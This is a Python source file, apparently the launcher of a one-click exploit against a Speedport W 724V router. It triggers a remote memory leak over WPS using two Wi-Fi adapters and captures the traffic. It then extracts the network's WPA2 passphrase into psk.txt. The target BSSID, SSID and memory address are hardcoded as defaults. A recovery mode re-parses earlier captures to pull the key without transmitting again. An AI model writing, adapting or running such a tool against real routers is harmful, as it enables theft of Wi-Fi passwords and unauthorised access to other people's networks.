#!/usr/bin/env python3
"""One-click W 724V memory read, live PCAP, and psk.txt beside this EXE."""

from __future__ import annotations

import argparse
import asyncio
import json
import uuid
from datetime import datetime, timezone
from pathlib import Path

from wifit3.device.manager import wlan_ifaces

import capture_live_pcap
from portable_core import application_dir, finalize_capture


DEFAULT_BSSID = "58:2a:f7:da:51:83"
DEFAULT_SSID = "WLAN-8YUCCZ"
DEFAULT_ADDRESS = 0x0044D158


async def execute(args: argparse.Namespace) -> int:
    base = application_dir()
    run_id = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%SZ-") + uuid.uuid4().hex[:6]
    run_dir = base / "runs" / run_id
    run_dir.mkdir(parents=True, exist_ok=False)
    pcap = run_dir / "wps-session.pcap"
    raw = run_dir / "wps-context.bin"
    psk = base / "psk.txt"
    report_path = run_dir / "result.json"
    report = {
        "target": {"ssid": args.ssid, "bssid": args.bssid, "channel": args.channel,
                   "read_address": f"0x{args.address:08x}", "read_length": args.length},
        "capture_card": args.capture_card,
        "transmit_card": args.transmit_card,
        "started_at_utc": datetime.now(timezone.utc).isoformat(),
        "pcap": pcap.name,
        "raw_context": raw.name,
    }
    capture_args = argparse.Namespace(
        bssid=args.bssid, ssid=args.ssid, channel=args.channel,
        capture_card=args.capture_card, transmit_card=args.transmit_card,
        mode="leak", address=args.address, length=args.length,
        wait=args.wait, pre_roll=args.pre_roll, post_roll=args.post_roll,
        out=pcap, raw_out=raw,
    )
    try:
        status = await capture_live_pcap.run(capture_args)
        if status != 0:
            report["status"] = "capture_failed"
            print("No verified memory response; psk.txt was not updated.")
            return 1
        result = finalize_capture(raw, pcap, psk, args.bssid)
        report.update({key: value for key, value in result.items() if key != "psk"})
        report["psk_characters"] = len(result["psk"])
        report["status"] = "success"
        print(f"PSK saved to {psk}")
        print(f"Live evidence saved to {run_dir}")
        return 0
    except Exception as exc:
        report["status"] = "error"
        report["error"] = str(exc)
        print(f"Experiment failed: {exc}")
        print("psk.txt was not updated.")
        return 1
    finally:
        report["finished_at_utc"] = datetime.now(timezone.utc).isoformat()
        report_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")


def self_test() -> int:
    cards = wlan_ifaces()
    print("Supported USB Wi-Fi adapters:")
    for card in cards:
        print(f"  {card.name}: {card.description}")
    if len(cards) < 2:
        print("Two distinct supported USB adapters are required for live PCAP capture.")
        return 1
    print("Ready for a one-click run against the configured W 724V profile.")
    return 0


def recover_existing_run(run_dir: Path, bssid: str) -> int:
    """Finish a captured run after a parser update, without transmitting again."""
    run_dir = run_dir.resolve()
    report_path = run_dir / "recovery.json"
    report = {"source_run": str(run_dir),
              "processed_at_utc": datetime.now(timezone.utc).isoformat()}
    try:
        result = finalize_capture(
            run_dir / "wps-context.bin", run_dir / "wps-session.pcap",
            application_dir() / "psk.txt", bssid)
        report.update({key: value for key, value in result.items() if key != "psk"})
        report["psk_characters"] = len(result["psk"])
        report["status"] = "success"
        print(f"PSK saved to {application_dir() / 'psk.txt'}")
        return 0
    except Exception as exc:
        report["status"] = "error"
        report["error"] = str(exc)
        print(f"Saved-run recovery failed: {exc}")
        return 1
    finally:
        report_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--ssid", default=DEFAULT_SSID)
    parser.add_argument("--bssid", default=DEFAULT_BSSID)
    parser.add_argument("--channel", type=int, default=1)
    parser.add_argument("--address", type=lambda text: int(text, 0), default=DEFAULT_ADDRESS)
    parser.add_argument("--length", type=int, default=768,
                        help="read enough memory for a 63-byte WPA2 passphrase")
    parser.add_argument("--capture-card", default="wlan1")
    parser.add_argument("--transmit-card", default="wlan0")
    parser.add_argument("--wait", type=float, default=8.0)
    parser.add_argument("--pre-roll", type=float, default=2.0)
    parser.add_argument("--post-roll", type=float, default=2.0)
    parser.add_argument("--self-test", action="store_true", help="list adapters without radio traffic")
    parser.add_argument("--recover-run", type=Path,
                        help="verify an existing run and write psk.txt without radio traffic")
    parser.add_argument("--no-pause", action="store_true", help="exit without waiting for Enter")
    args = parser.parse_args()
    if not 537 <= args.length <= 1398:
        parser.error("--length must be between 537 and 1398 to fit a full passphrase")
    try:
        if args.self_test:
            return self_test()
        if args.recover_run:
            return recover_existing_run(args.recover_run, args.bssid)
        return asyncio.run(execute(args))
    finally:
        if not args.self_test and not args.no_pause:
            try:
                input("Press Enter to close this window...")
            except EOFError:
                pass


if __name__ == "__main__":
    raise SystemExit(main())
